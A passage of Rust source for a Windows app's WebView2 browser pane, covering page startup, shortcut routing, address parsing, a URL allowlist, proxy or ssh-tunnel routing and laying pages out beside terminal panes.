// 20. Browser panes
//
// A browser pane sits beside the terminals, as in cmux: a web page (WebView2, the Edge engine
// every Windows 11 has) under a bar with back, forward, reload, the address and DevTools. Its
// id comes from the same counter as the chats, so the layout places it like any pane, and a
// pane's tabs (see 8d) can hold it beside terminals, as in cmux. Its tab shows the page's title.
//
// How the page shows: gpui draws the whole window through DirectComposition, above any child
// window, and the page is a child window. So the panel's background leaves a hole where each
// page sits (see `fill_around`), and whatever gpui draws over a page covers it. A page is
// hidden whenever its pane is not drawn (its tab is not the one shown, or another workspace
// is on screen) or something is drawn over it (the notifications panel, the palette, a tab
// being dragged), so it never takes clicks meant for something on top of it.
//
// The keys: a click in the page gives it the keys. The app's shortcuts still work there,
// because the page hands them over before it acts on them, so Alt+arrow or a click on any other
// pane takes the keys back. Ctrl+L (or a click on the address) types an address instead.

use std::cell::RefCell;
use std::path::Path;
use std::rc::Rc;

use crate::rgb;
use async_channel::Sender;
use gpui::{
    Bounds, ClipboardItem, Context, Div, Keystroke, MouseButton, Pixels, SharedString, Stateful,
    Window, canvas, div, fill, prelude::*, px,
};
use raw_window_handle::{HasWindowHandle, RawWindowHandle};
use serde_json::{Value, json};
use webview2_com::Microsoft::Web::WebView2::Win32::*;
use webview2_com::{
    AcceleratorKeyPressedEventHandler, CallDevToolsProtocolMethodCompletedHandler, CoTaskMemPWSTR,
    CoreWebView2EnvironmentOptions, CreateCoreWebView2ControllerCompletedHandler,
    CreateCoreWebView2EnvironmentCompletedHandler, DocumentTitleChangedEventHandler,
    FocusChangedEventHandler, NavigationCompletedEventHandler, NavigationStartingEventHandler,
    NewWindowRequestedEventHandler, SourceChangedEventHandler, WebMessageReceivedEventHandler,
};
use windows::Win32::Foundation::{HWND, RECT};
use windows::Win32::UI::Input::KeyboardAndMouse::{GetKeyState, SetFocus, VIRTUAL_KEY};
use windows::Win32::UI::Input::KeyboardAndMouse::{VK_CONTROL, VK_MENU, VK_SHIFT};
use windows::core::{HSTRING, PCWSTR, PWSTR};

use super::{
    AiConsole, CLOSE_HOVER, HEADER, MAX_CHATS, Rect, TEXT, config, icon, row_background,
    settings_folder,
};
use crate::browsercfg::{self, BrowserSettings, Visit};
use crate::ssh::Remote;

// 20.1 Pages

/// What a page tells the window, from WebView2's callbacks on the window thread.
pub enum News {
    /// The address, title or loading state changed, so the bar redraws.
    Changed,
    /// A click in this pane's page gave it the keys.
    Clicked(u64),
    /// An app shortcut pressed while a page had the keys, like Alt+Right.
    Key(Keystroke),
    /// Grab mode picked an element: the text for the clipboard.
    Grabbed(String),
}

/// The addresses visited, shared by every page and saved in the settings folder.
pub type History = Rc<RefCell<Vec<Visit>>>;

/// A page's way round, and the ssh behind it if there is one.
type Routed = Option<(Via, Option<Tunnel>)>;

/// The ssh that carries a remote page's traffic, and the page's own cookie folder.
pub struct Tunnel {
    child: std::process::Child,
    folder: std::path::PathBuf,
}

/// How a page reaches the web when not directly: a proxy address for the page engine, and
/// what the pane says.
pub struct Via {
    pub server: String,
    pub label: String,
    /// Addresses on this machine (localhost) go through it too: they mean the host's own.
    pub loopback: bool,
}

/// One browser pane: its page, and the address being typed while the address bar has the keys.
pub struct Browser {
    pub id: u64,
    page: Rc<RefCell<Page>>,
    pub typing: Option<String>,
    /// "via user@host" or "via proxy", when its pages go another way.
    pub via: Option<String>,
    /// The ssh that carries a remote page's traffic, ended with the pane.
    tunnel: Option<Tunnel>,
}

/// The two WebView2 objects a ready page has: the window part and the web part.
#[derive(Clone)]
struct Ready {
    controller: ICoreWebView2Controller,
    webview: ICoreWebView2,
}

/// Work for a page once it is ready, or told why it never will be.
type Waiting = Box<dyn FnOnce(Result<&Ready, &str>)>;

/// The page's state, shared with its callbacks (all on the window thread).
#[derive(Default)]
struct Page {
    ready: Option<Ready>,
    waiting: Vec<Waiting>,
    problem: Option<String>,
    url: String,
    title: String,
    /// Where the page is now, in the window's physical pixels; None while hidden.
    placed: Option<RECT>,
    has_keys: bool,
    /// From a navigation's start to its end, and the answers waiting for that end.
    loading: bool,
    on_load: Vec<Shared>,
    /// What the page printed with console.log and the errors it threw, oldest first.
    console: Vec<Value>,
    errors: Vec<Value>,
    /// Why the last address was not opened here (not allowed, or sent to the system browser).
    notice: Option<String>,
    /// Focus mode: every key goes to the page. Esc twice ends it.
    focus_mode: bool,
    last_esc: Option<std::time::Instant>,
    /// Design mode and grab mode, which run in the page (see browser_design.js, browser_grab.js).
    design: bool,
    grab: bool,
    last_grab: String,
}

impl Browser {
    /// Start a page in the window. WebView2 starts in the background, so the pane shows
    /// "Starting" until it is ready; anything asked of it before then waits.
    fn open(
        id: u64,
        window: HWND,
        url: &str,
        folder: &Path,
        news: Sender<News>,
        history: History,
        via: Routed,
    ) -> Self {
        let page = Rc::new(RefCell::new(Page::default()));
        page.borrow_mut().url = url.to_string();
        let (via, tunnel) = via.map_or((None, None), |(via, tunnel)| (Some(via), tunnel));
        let label = via.as_ref().map(|via| via.label.clone());
        start_page(&page, id, window, folder, news, history, via.as_ref());

        let typing = url.is_empty().then(String::new);
        let browser = Self {
            id,
            page,
            typing,
            via: label,
            tunnel,
        };
        if !url.is_empty() {
            browser.navigate(url);
        }
        browser
    }

    /// The page's address, for the bar, the API and session restore.
    pub fn url(&self) -> String {
        self.page.borrow().url.clone()
    }

    pub fn title(&self) -> String {
        self.page.borrow().title.clone()
    }

    /// Its tab's name: the page's title, else its address, else "New tab".
    pub fn label(&self) -> SharedString {
        let page = self.page.borrow();
        let name = [&page.title, &page.url]
            .into_iter()
            .find(|text| !text.is_empty());
        name.map_or_else(|| "New tab".into(), |name| name.clone().into())
    }

    pub fn has_keys(&self) -> bool {
        self.page.borrow().has_keys
    }

    /// Run `work` on the page now, or once it is ready. The page's state is not borrowed
    /// while it runs, since WebView2 may call back into it straight away.
    fn when_ready(&self, work: impl FnOnce(Result<&Ready, &str>) + 'static) {
        let now = {
            let mut page = self.page.borrow_mut();
            match (&page.ready, &page.problem) {
                (Some(ready), _) => Ok(ready.clone()),
                (None, Some(problem)) => Err(problem.clone()),
                (None, None) => {
                    page.waiting.push(Box::new(work));
                    return;
                }
            }
        };
        match now {
            Ok(ready) => work(Ok(&ready)),
            Err(problem) => work(Err(&problem)),
        }
    }

    pub fn navigate(&self, url: &str) {
        self.page.borrow_mut().loading = true;
        let url = HSTRING::from(url);
        self.when_ready(move |ready| {
            if let Ok(ready) = ready {
                let _ = unsafe { ready.webview.Navigate(&url) };
            }
        });
    }

    pub fn back(&self) {
        self.when_ready(|ready| {
            if let Ok(ready) = ready {
                let _ = unsafe { ready.webview.GoBack() };
            }
        });
    }

    pub fn forward(&self) {
        self.when_ready(|ready| {
            if let Ok(ready) = ready {
                let _ = unsafe { ready.webview.GoForward() };
            }
        });
    }

    pub fn reload(&self) {
        self.when_ready(|ready| {
            if let Ok(ready) = ready {
                let _ = unsafe { ready.webview.Reload() };
            }
        });
    }

    /// DevTools open in their own window, as in Edge.
    pub fn devtools(&self) {
        self.when_ready(|ready| {
            if let Ok(ready) = ready {
                let _ = unsafe { ready.webview.OpenDevToolsWindow() };
            }
        });
    }

    /// Reload without the cache (Ctrl+F5).
    pub fn hard_reload(&self) {
        self.when_ready(|ready| {
            if let Ok(ready) = ready {
                cdp(
                    ready,
                    "Page.reload",
                    &json!({ "ignoreCache": true }),
                    |_| {},
                );
            }
        });
    }

    /// Zoom the page: "in", "out" or "reset".
    pub fn zoom_by(&self, how: &'static str) {
        self.when_ready(move |ready| {
            if let Ok(ready) = ready {
                let _ = zoom(ready, &json!({ "how": how }));
            }
        });
    }

    /// Focus mode on or off (None flips it). Says whether it is on now.
    pub fn focus_mode(&self, on: Option<bool>) -> bool {
        let mut page = self.page.borrow_mut();
        page.focus_mode = on.unwrap_or(!page.focus_mode);
        page.focus_mode
    }

    /// Design mode on or off (None flips it), run in the page. Says whether it is on now.
    pub fn design_mode(&self, on: Option<bool>) -> bool {
        let now = {
            let mut page = self.page.borrow_mut();
            page.design = on.unwrap_or(!page.design);
            page.design
        };
        self.run_mode(DESIGN_SCRIPT, now);
        now
    }

    /// Grab mode on or off (None flips it), run in the page. Says whether it is on now.
    pub fn grab_mode(&self, on: Option<bool>) -> bool {
        let now = {
            let mut page = self.page.borrow_mut();
            page.grab = on.unwrap_or(!page.grab);
            page.grab
        };
        self.run_mode(GRAB_SCRIPT, now);
        now
    }

    fn run_mode(&self, script: &'static str, on: bool) {
        self.when_ready(move |ready| {
            if let Ok(ready) = ready {
                evaluate(ready, format!("({script})({on})"), |_| {});
            }
        });
    }

    /// The modes that are on, for the pane's top line.
    pub fn modes(&self) -> String {
        let page = self.page.borrow();
        let on = [
            (page.focus_mode, "focus"),
            (page.design, "design"),
            (page.grab, "grab"),
        ];
        on.iter()
            .filter(|(on, _)| *on)
            .map(|(_, name)| *name)
            .collect::<Vec<_>>()
            .join(" ")
    }

    /// Give the page the keys.
    pub fn focus_page(&self) {
        self.when_ready(|ready| {
            if let Ok(ready) = ready {
                let reason = COREWEBVIEW2_MOVE_FOCUS_REASON_PROGRAMMATIC;
                let _ = unsafe { ready.controller.MoveFocus(reason) };
            }
        });
    }
}

impl Drop for Browser {
    /// Closing the pane ends its page.
    fn drop(&mut self) {
        let ready = self.page.borrow().ready.clone();
        if let Some(ready) = ready {
            let _ = unsafe { ready.controller.Close() };
        }
        if let Some(tunnel) = &mut self.tunnel {
            let _ = tunnel.child.kill();
            let _ = tunnel.child.wait();
            // Its cookies were only ever for this one tunnel.
            let _ = std::fs::remove_dir_all(&tunnel.folder);
        }
    }
}

/// Put a page at `rect` and show it, or hide it with None. Only a change reaches WebView2.
/// A page that isn't ready yet is put there by the first draw after it is.
fn place(page: &RefCell<Page>, rect: Option<RECT>) {
    let controller = {
        let mut page = page.borrow_mut();
        let Some(ready) = &page.ready else {
            return;
        };
        if page.placed == rect {
            return;
        }
        let controller = ready.controller.clone();
        page.placed = rect;
        controller
    };

    unsafe {
        match rect {
            Some(rect) => {
                let _ = controller.SetBounds(rect);
                let _ = controller.SetIsVisible(true);
            }
            None => {
                let _ = controller.SetIsVisible(false);
            }
        }
    }
}

/// The window's own handle, the parent of every page.
fn window_handle(window: &Window) -> Option<HWND> {
    match HasWindowHandle::window_handle(window).ok()?.as_raw() {
        RawWindowHandle::Win32(handle) => Some(HWND(handle.hwnd.get() as *mut _)),
        _ => None,
    }
}

// 20.2 Starting a page

/// Ask WebView2 for a page in `window`; `ready` or `failed` runs when it answers. Its cookies
/// and cache live in `folder`, the app's settings folder.
fn start_page(
    page: &Rc<RefCell<Page>>,
    id: u64,
    window: HWND,
    folder: &Path,
    news: Sender<News>,
    history: History,
    via: Option<&Via>,
) {
    let (made, news_now) = (page.clone(), news.clone());
    let on_environment = Box::new(move |result: windows::core::Result<()>, environment| {
        let environment: Option<ICoreWebView2Environment> = environment;
        let Some(environment) = environment.filter(|_| result.is_ok()) else {
            failed(&made, &news, "WebView2 is missing or could not start");
            return Ok(());
        };

        let page = made.clone();
        let news_too = news.clone();
        let on_controller = Box::new(move |result: windows::core::Result<()>, controller| {
            let controller: Option<ICoreWebView2Controller> = controller;
            match controller.filter(|_| result.is_ok()) {
                Some(controller) => ready(&page, id, controller, news_too, &history),
                None => failed(&page, &news_too, "the page could not start"),
            }
            Ok(())
        });
        let handler = CreateCoreWebView2ControllerCompletedHandler::create(on_controller);
        if unsafe { environment.CreateCoreWebView2Controller(window, &handler) }.is_err() {
            failed(&made, &news, "the page could not start");
        }
        Ok(())
    });

    let handler = CreateCoreWebView2EnvironmentCompletedHandler::create(on_environment);
    let folder = HSTRING::from(folder.as_os_str());
    let arguments = via
        .map(|via| engine_arguments(&via.server, via.loopback))
        .unwrap_or_default();
    let options: ICoreWebView2EnvironmentOptions = CoreWebView2EnvironmentOptions::default().into();
    let arguments = HSTRING::from(arguments);
    let asked = unsafe {
        let _ = options.SetAdditionalBrowserArguments(PCWSTR(arguments.as_ptr()));
        CreateCoreWebView2EnvironmentWithOptions(PCWSTR::null(), &folder, &options, &handler)
    };
    if asked.is_err() {
        failed(page, &news_now, "WebView2 is missing or could not start");
    }
}

/// The page could not start: say why in the pane, and tell everything waiting on it.
fn failed(page: &RefCell<Page>, news: &Sender<News>, why: &str) {
    let waiting = {
        let mut page = page.borrow_mut();
        page.problem = Some(why.to_string());
        std::mem::take(&mut page.waiting)
    };
    for work in waiting {
        work(Err(why));
    }
    let _ = news.try_send(News::Changed);
}

/// The page is ready: listen to it, then do what waited for it.
fn ready(
    page: &Rc<RefCell<Page>>,
    id: u64,
    controller: ICoreWebView2Controller,
    news: Sender<News>,
    history: &History,
) {
    let Ok(webview) = (unsafe { controller.CoreWebView2() }) else {
        failed(page, &news, "the page could not start");
        return;
    };
    let _ = unsafe { controller.SetIsVisible(false) };
    let _ = listen(page, id, &controller, &webview, &news, history);
    let zoom = crate::settings::browser().zoom;
    if (zoom - 1.0).abs() > f64::EPSILON {
        let _ = unsafe { controller.SetZoomFactor(zoom) };
    }

    let ready = Ready {
        controller,
        webview,
    };
    let waiting = {
        let mut page = page.borrow_mut();
        page.ready = Some(ready.clone());
        std::mem::take(&mut page.waiting)
    };
    for work in waiting {
        work(Ok(&ready));
    }
    let _ = news.try_send(News::Changed);
}

/// What the page reports back: its address and title, the keys, what it printed, and new
/// windows, which open in the same pane instead of popping up.
fn listen(
    page: &Rc<RefCell<Page>>,
    id: u64,
    controller: &ICoreWebView2Controller,
    webview: &ICoreWebView2,
    news: &Sender<News>,
    history: &History,
) -> windows::core::Result<()> {
    let mut token = 0i64;

    unsafe {
        let (page, news) = (page.clone(), news.clone());
        let handler = SourceChangedEventHandler::create(Box::new(move |webview, args| {
            if let Some(webview) = webview {
                page.borrow_mut().url = read_text(|text| webview.Source(text));
            }
            // A new document starts without the modes that run inside the page.
            let mut new_document = windows::core::BOOL::default();
            let known = args.is_some_and(|args| args.IsNewDocument(&mut new_document).is_ok());
            if known && new_document.as_bool() {
                let mut page = page.borrow_mut();
                (page.design, page.grab) = (false, false);
            }
            let _ = news.try_send(News::Changed);
            Ok(())
        }));
        webview.add_SourceChanged(&handler, &mut token)?;
    }

    unsafe {
        let (page, news) = (page.clone(), news.clone());
        let handler = DocumentTitleChangedEventHandler::create(Box::new(move |webview, _| {
            if let Some(webview) = webview {
                page.borrow_mut().title = read_text(|text| webview.DocumentTitle(text));
            }
            let _ = news.try_send(News::Changed);
            Ok(())
        }));
        webview.add_DocumentTitleChanged(&handler, &mut token)?;
    }

    unsafe {
        let (started, news_now) = (page.clone(), news.clone());
        let handler = NavigationStartingEventHandler::create(Box::new(move |_, args| {
            started.borrow_mut().loading = true;
            let Some(args) = args else {
                return Ok(());
            };
            let url = read_text(|text| args.Uri(text));
            let refused = match navigation_rule(&crate::settings::browser(), &url) {
                Rule::Open => {
                    started.borrow_mut().notice = None;
                    return Ok(());
                }
                Rule::Blocked(why) => why,
                Rule::External => {
                    crate::links::note_link(&url);
                    crate::links::open_link(&url);
                    let host = browsercfg::host_of(&url).unwrap_or_default();
                    format!("Opened in your browser: {host}")
                }
            };

            // The page stays where it was; whoever waited for the load is told why not.
            args.SetCancel(true)?;
            let waiting = {
                let mut page = started.borrow_mut();
                page.loading = false;
                page.notice = Some(refused.clone());
                std::mem::take(&mut page.on_load)
            };
            for shared in waiting {
                answer_once(&shared, Err(refused.clone()));
            }
            let _ = news_now.try_send(News::Changed);
            Ok(())
        }));
        webview.add_NavigationStarting(&handler, &mut token)?;

        let (page, news, history) = (page.clone(), news.clone(), history.clone());
        let handler = NavigationCompletedEventHandler::create(Box::new(move |_, _| {
            let (waiting, url, title) = {
                let mut page = page.borrow_mut();
                page.loading = false;
                (
                    std::mem::take(&mut page.on_load),
                    page.url.clone(),
                    page.title.clone(),
                )
            };
            let mut seen = history.borrow_mut();
            browsercfg::visit(&mut seen, &url, &title, 1);
            browsercfg::save_history(&history_file(), &seen);
            drop(seen);
            for shared in waiting {
                answer_once(&shared, Ok(json!({ "url": url, "title": title })));
            }
            let _ = news.try_send(News::Changed);
            Ok(())
        }));
        webview.add_NavigationCompleted(&handler, &mut token)?;
    }

    unsafe {
        let (got, news) = (page.clone(), news.clone());
        let handler = FocusChangedEventHandler::create(Box::new(move |_, _| {
            got.borrow_mut().has_keys = true;
            let _ = news.try_send(News::Clicked(id));
            Ok(())
        }));
        controller.add_GotFocus(&handler, &mut token)?;

        let page = page.clone();
        let handler = FocusChangedEventHandler::create(Box::new(move |_, _| {
            page.borrow_mut().has_keys = false;
            Ok(())
        }));
        controller.add_LostFocus(&handler, &mut token)?;
    }

    unsafe {
        let (news, page) = (news.clone(), page.clone());
        let handler = AcceleratorKeyPressedEventHandler::create(Box::new(move |_, args| {
            if let Some(args) = args {
                page_key(&args, &page, &news)?;
            }
            Ok(())
        }));
        controller.add_AcceleratorKeyPressed(&handler, &mut token)?;
    }

    unsafe {
        let handler = NewWindowRequestedEventHandler::create(Box::new(move |webview, args| {
            if let (Some(webview), Some(args)) = (webview, args) {
                let url = read_text(|text| args.Uri(text));
                args.SetHandled(true)?;
                if is_web_address(&url) {
                    webview.Navigate(&HSTRING::from(url))?;
                }
            }
            Ok(())
        }));
        webview.add_NewWindowRequested(&handler, &mut token)?;
    }

    unsafe {
        let (page, news) = (page.clone(), news.clone());
        let handler = WebMessageReceivedEventHandler::create(Box::new(move |_, args| {
            if let Some(args) = args {
                let text = read_text(|text| args.TryGetWebMessageAsString(text));
                let grabbed = heard(&mut page.borrow_mut(), &text);
                if let Some(grabbed) = grabbed {
                    let _ = news.try_send(News::Grabbed(grabbed));
                }
            }
            Ok(())
        }));
        webview.add_WebMessageReceived(&handler, &mut token)?;

        let script = HSTRING::from(CONSOLE_SCRIPT);
        webview.AddScriptToExecuteOnDocumentCreated(&script, None)?;
    }
    Ok(())
}

/// A string WebView2 hands over, which this side must free.
fn read_text(get: impl FnOnce(*mut PWSTR) -> windows::core::Result<()>) -> String {
    let mut text = PWSTR::null();
    if get(&mut text).is_err() || text.is_null() {
        return String::new();
    }
    let read = unsafe { text.to_string() }.unwrap_or_default();
    drop(CoTaskMemPWSTR::from(text));
    read
}

// 20.3 Keys

/// What a key does in a browser pane, as in cmux (Cmd there is Ctrl here). The palette
/// lists these too (see ACTIONS).
#[derive(Clone, Copy, PartialEq, Debug)]
pub enum PageKey {
    Address,
    Back,
    Forward,
    Reload,
    DevTools,
    ZoomIn,
    ZoomOut,
    ZoomReset,
    HardReload,
    FocusMode,
    Design,
    Grab,
}

pub fn page_key_for(keystroke: &Keystroke) -> Option<PageKey> {
    match keystroke.unparse().as_str() {
        "ctrl-l" => Some(PageKey::Address),
        "ctrl-[" => Some(PageKey::Back),
        "ctrl-]" => Some(PageKey::Forward),
        "ctrl-r" | "f5" => Some(PageKey::Reload),
        "f12" => Some(PageKey::DevTools),
        "ctrl-f5" => Some(PageKey::HardReload),
        "ctrl-alt-enter" => Some(PageKey::FocusMode),
        "ctrl-alt-shift-i" => Some(PageKey::Design),
        "ctrl-alt-shift-g" => Some(PageKey::Grab),
        _ => None,
    }
}

/// The key WebView2 reports, as gpui would name it ("ctrl-shift-d", "alt-left"). None for a
/// key no app shortcut uses. Like gpui, Shift with a sign key gives the shifted sign and no
/// "shift-": Ctrl+Shift+] is "ctrl-}".
fn keystroke_for(vk: u32, ctrl: bool, alt: bool, shift: bool) -> Option<Keystroke> {
    let signs = [
        (0xdb, "[", "{"),
        (0xdd, "]", "}"),
        (0xbb, "=", "+"),
        (0xbd, "-", "_"),
        (0xbc, ",", "<"),
    ];
    if let Some((_, plain, shifted)) = signs.into_iter().find(|&(key, ..)| key == vk) {
        let name = if shift { shifted } else { plain };
        return keystroke_for_name(name, ctrl, alt, false);
    }

    let name = match vk {
        0x30..=0x39 | 0x41..=0x5a => char::from_u32(vk)?.to_ascii_lowercase().to_string(),
        0x25 => "left".into(),
        0x26 => "up".into(),
        0x27 => "right".into(),
        0x28 => "down".into(),
        0x0d => "enter".into(),
        0x09 => "tab".into(),
        0x1b => "escape".into(),
        0x70..=0x7b => format!("f{}", vk - 0x6f),
        _ => return None,
    };
    keystroke_for_name(&name, ctrl, alt, shift)
}

fn keystroke_for_name(name: &str, ctrl: bool, alt: bool, shift: bool) -> Option<Keystroke> {
    let mut text = String::new();
    for (held, word) in [(ctrl, "ctrl-"), (alt, "alt-"), (shift, "shift-")] {
        if held {
            text.push_str(word);
        }
    }
    text.push_str(name);
    Keystroke::parse(&text).ok()
}

/// Whether this Esc is the second of two close together, which ends focus mode. `last` is when
/// the one before it came; it is used up by the second.
fn second_escape(last: &mut Option<std::time::Instant>, now: std::time::Instant) -> bool {
    let twice = last.is_some_and(|before| now.duration_since(before) < FOCUS_EXIT);
    *last = if twice { None } else { Some(now) };
    twice
}

/// How soon the second Esc must follow the first to end focus mode.
const FOCUS_EXIT: std::time::Duration = std::time::Duration::from_millis(700);

/// A key pressed while a page has the keys. App shortcuts, and the pane's own Ctrl+L, Ctrl+[
/// and Ctrl+], go to the app instead of the page. Reload and F12 stay the page's own.
fn page_key(
    args: &ICoreWebView2AcceleratorKeyPressedEventArgs,
    page: &Rc<RefCell<Page>>,
    news: &Sender<News>,
) -> windows::core::Result<()> {
    let mut kind = COREWEBVIEW2_KEY_EVENT_KIND::default();
    let mut vk = 0u32;
    unsafe {
        args.KeyEventKind(&mut kind)?;
        args.VirtualKey(&mut vk)?;
    }
    let down = [
        COREWEBVIEW2_KEY_EVENT_KIND_KEY_DOWN,
        COREWEBVIEW2_KEY_EVENT_KIND_SYSTEM_KEY_DOWN,
    ];
    if !down.contains(&kind) {
        return Ok(());
    }

    let held = |key: VIRTUAL_KEY| unsafe { GetKeyState(i32::from(key.0)) } < 0;
    let Some(keystroke) = keystroke_for(vk, held(VK_CONTROL), held(VK_MENU), held(VK_SHIFT)) else {
        return Ok(());
    };
    let key = page_key_for(&keystroke);

    // Focus mode: the page takes every key, so a page's own shortcuts work. Only Esc twice and
    // the focus key itself still reach the app.
    if page.borrow().focus_mode {
        if keystroke.key == "escape" {
            let ended = {
                let mut page = page.borrow_mut();
                let twice = second_escape(&mut page.last_esc, std::time::Instant::now());
                page.focus_mode &= !twice;
                twice
            };
            if ended {
                let _ = news.try_send(News::Changed);
            }
            return Ok(());
        }
        if key != Some(PageKey::FocusMode) {
            return Ok(());
        }
    }

    // Reload, hard reload and DevTools stay the page's own; the pane's other keys are the app's.
    let pane_key = matches!(
        key,
        Some(
            PageKey::Address
                | PageKey::Back
                | PageKey::Forward
                | PageKey::FocusMode
                | PageKey::Design
                | PageKey::Grab
        )
    );
    let apps =
        super::shortcut(&keystroke).is_some() || super::termui::page_key_is_the_apps(&keystroke);
    if apps || pane_key {
        unsafe { args.SetHandled(true)? };
        let _ = news.try_send(News::Key(keystroke));
    }
    Ok(())
}

/// Typing in the address bar. Says whether Enter or Escape ended it.
fn type_address(typed: &mut String, keystroke: &Keystroke, paste: Option<String>) -> Typed {
    let plain = !keystroke.modifiers.control && !keystroke.modifiers.alt;
    match keystroke.key.as_str() {
        "enter" => return Typed::Done,
        "escape" => return Typed::Dropped,
        "backspace" => {
            typed.pop();
        }
        "v" if keystroke.modifiers.control => {
            let text = paste.unwrap_or_default();
            typed.push_str(text.lines().next().unwrap_or_default().trim());
        }
        // gpui on Windows gives the space bar no text.
        "space" if plain => typed.push(' '),
        _ if plain => typed.push_str(keystroke.key_char.as_deref().unwrap_or_default()),
        _ => {}
    }
    Typed::Typing
}

#[derive(PartialEq, Debug)]
enum Typed {
    Typing,
    Done,
    Dropped,
}

// 20.4 Addresses

/// Whether a page may be opened without the owner typing it: http, https and about:blank.
/// A saved session or a page's new window must not reach javascript: or file: addresses.
pub fn is_web_address(url: &str) -> bool {
    let lower = url.trim().to_ascii_lowercase();
    lower.starts_with("http://") || lower.starts_with("https://") || lower == "about:blank"
}

/// Where the address bar goes for what was typed: a web address as typed, a host like
/// "example.com" or "localhost:3000" with its scheme added, a file path as a file address,
/// and any other words as a search. None for nothing typed.
pub fn address_for(typed: &str) -> Option<String> {
    let typed = typed.trim();
    if typed.is_empty() {
        return None;
    }

    // A known scheme stays as typed. "localhost:3000" has a colon but no scheme.
    let schemes = [
        "http:",
        "https:",
        "file:",
        "about:",
        "data:",
        "view-source:",
        "edge:",
    ];
    let lower = typed.to_ascii_lowercase();
    if schemes.iter().any(|scheme| lower.starts_with(scheme)) {
        return Some(typed.to_string());
    }

    // C:\site\index.html or \\server\share\page.html.
    let bytes = typed.as_bytes();
    let drive = bytes.len() > 2 && bytes[1] == b':' && typed[2..].starts_with(['\\', '/']);
    if drive || typed.starts_with(r"\\") {
        let path = typed.replace('\\', "/");
        let path = path.trim_start_matches('/');
        let path = encode(path, |byte| byte == b'/' || byte == b':');
        let host = if drive { "/" } else { "" };
        return Some(format!("file:///{host}{path}").replace("file:////", "file:///"));
    }

    // One word with a dot, a port or "localhost" is a host. Local ones get plain http.
    let host = typed.split(['/', '?', '#']).next().unwrap_or_default();
    let name = host.rsplit_once(':').map_or(host, |(name, port)| {
        if port.chars().all(|c| c.is_ascii_digit()) {
            name
        } else {
            host
        }
    });
    let one_word = !typed.contains(char::is_whitespace);
    let looks_like_host = name.contains('.') || name == "localhost" || name != host;
    if one_word && looks_like_host && !name.is_empty() {
        let local = ["localhost", "127.0.0.1", "[::1]", "0.0.0.0"].contains(&name);
        let scheme = if local { "http" } else { "https" };
        return Some(format!("{scheme}://{typed}"));
    }

    Some(crate::settings::browser().search_url(typed))
}

/// Percent-encode everything but letters, digits, `-._~` and what `keep` allows.
fn encode(text: &str, keep: impl Fn(u8) -> bool) -> String {
    let mut out = String::new();
    for byte in text.bytes() {
        let plain = byte.is_ascii_alphanumeric() || b"-._~".contains(&byte) || keep(byte);
        if plain {
            out.push(byte as char);
        } else {
            out.push_str(&format!("%{byte:02X}"));
        }
    }
    out
}

/// What the settings say about opening an address in a pane.
#[derive(PartialEq, Debug)]
enum Rule {
    Open,
    Blocked(String),
    External,
}

/// Where an address may open. A page's own scripts and links pass through here too, since it
/// runs on every navigation. An address the system browser always takes goes there first.
fn navigation_rule(set: &BrowserSettings, url: &str) -> Rule {
    if is_web_address(url) && !url.starts_with("about:") && set.is_external(url) {
        return Rule::External;
    }
    if !set.allows(url) {
        let name = browsercfg::host_of(url).unwrap_or_else(|| url.chars().take(40).collect());
        return Rule::Blocked(format!("Blocked: {name} is not in urlAllowlist"));
    }
    Rule::Open
}

/// The command line the page engine starts with to reach the web through `server`.
fn engine_arguments(server: &str, loopback: bool) -> String {
    let bypass = if loopback {
        " --proxy-bypass-list=<-loopback>"
    } else {
        ""
    };
    format!("--proxy-server={server}{bypass}")
}

fn history_file() -> std::path::PathBuf {
    settings_folder().join("browser-history.tsv")
}

// 20.5 Placing pages

/// The rectangles that cover `area` except the `holes` (the pages), for the panel's
/// background. Bands from top to bottom, and in each band the stretches no hole covers.
fn fill_around(area: Rect, holes: &[Rect]) -> Vec<Rect> {
    let (top, bottom) = (area.y, area.y + area.h);
    let (left, right) = (area.x, area.x + area.w);

    let mut cuts = vec![top, bottom];
    for hole in holes {
        cuts.push(hole.y.clamp(top, bottom));
        cuts.push((hole.y + hole.h).clamp(top, bottom));
    }
    cuts.sort_by(f32::total_cmp);
    cuts.dedup();

    let mut out = Vec::new();
    for band in cuts.windows(2) {
        let (y, end) = (band[0], band[1]);
        let mut spans: Vec<(f32, f32)> = holes
            .iter()
            .filter(|hole| hole.y < end && hole.y + hole.h > y)
            .map(|hole| {
                (
                    hole.x.clamp(left, right),
                    (hole.x + hole.w).clamp(left, right),
                )
            })
            .collect();
        spans.sort_by(|a, b| a.0.total_cmp(&b.0));

        let mut x = left;
        for (from, to) in spans {
            if from > x {
                out.push(Rect {
                    x,
                    y,
                    w: from - x,
                    h: end - y,
                });
            }
            x = x.max(to);
        }
        if right > x {
            out.push(Rect {
                x,
                y,
                w: right - x,
                h: end - y,
            });
        }
    }
    out
}

/// A place in the window's logical pixels as WebView2 wants it: physical pixels, edges
/// rounded to whole pixels.
fn physical(place: Rect, scale: f32) -> RECT {
    let at = |value: f32| (value * scale).round() as i32;
    RECT {
        left: at(place.x),
        top: at(place.y),
        right: at(place.x + place.w),
        bottom: at(place.y + place.h),
    }
}

fn rect_of(bounds: Bounds<Pixels>) -> Rect {
    Rect {
        x: f32::from(bounds.origin.x),
        y: f32::from(bounds.origin.y),
        w: f32::from(bounds.size.width),
        h: f32::from(bounds.size.height),
    }
}

/// Every browser pane, and what they share with the window.
pub struct Browsers {
    pub list: Vec<Browser>,
    /// The window, known from the first draw: every page is its child.
    window: Option<HWND>,
    news: Sender<News>,
    /// The panes whose pages show in this frame, and where each sits, in window pixels,
    /// for the background.
    shown: Vec<u64>,
    holes: Rc<RefCell<Vec<Rect>>>,
    /// The pane with the keys at the last draw, and whether its page wanted them.
    had_keys: Option<(Option<u64>, bool)>,
    /// The addresses visited, for the address bar's suggestions.
    pub history: History,
}

impl Browsers {
    /// No browsers yet. News from pages wakes the window, which redraws or acts on it.
    /// The window is known now, so a restored session can open its pages at once.
    pub fn new(window: &mut Window, cx: &mut Context<AiConsole>) -> Self {
        let (news, heard) = async_channel::unbounded();
        cx.spawn_in(window, async move |this, cx| {
            while let Ok(news) = heard.recv().await {
                let _ = this.update_in(cx, |console, _, cx| {
                    console.browser_news(news, cx);
                    cx.notify();
                });
            }
        })
        .detach();

        Self {
            list: Vec::new(),
            window: window_handle(window),
            news,
            shown: Vec::new(),
            holes: Rc::default(),
            had_keys: None,
            history: Rc::new(RefCell::new(browsercfg::load_history(&history_file()))),
        }
    }

    pub fn get(&self, id: u64) -> Option<&Browser> {
        self.list.iter().find(|browser| browser.id == id)
    }

    pub fn get_mut(&mut self, id: u64) -> Option<&mut Browser> {
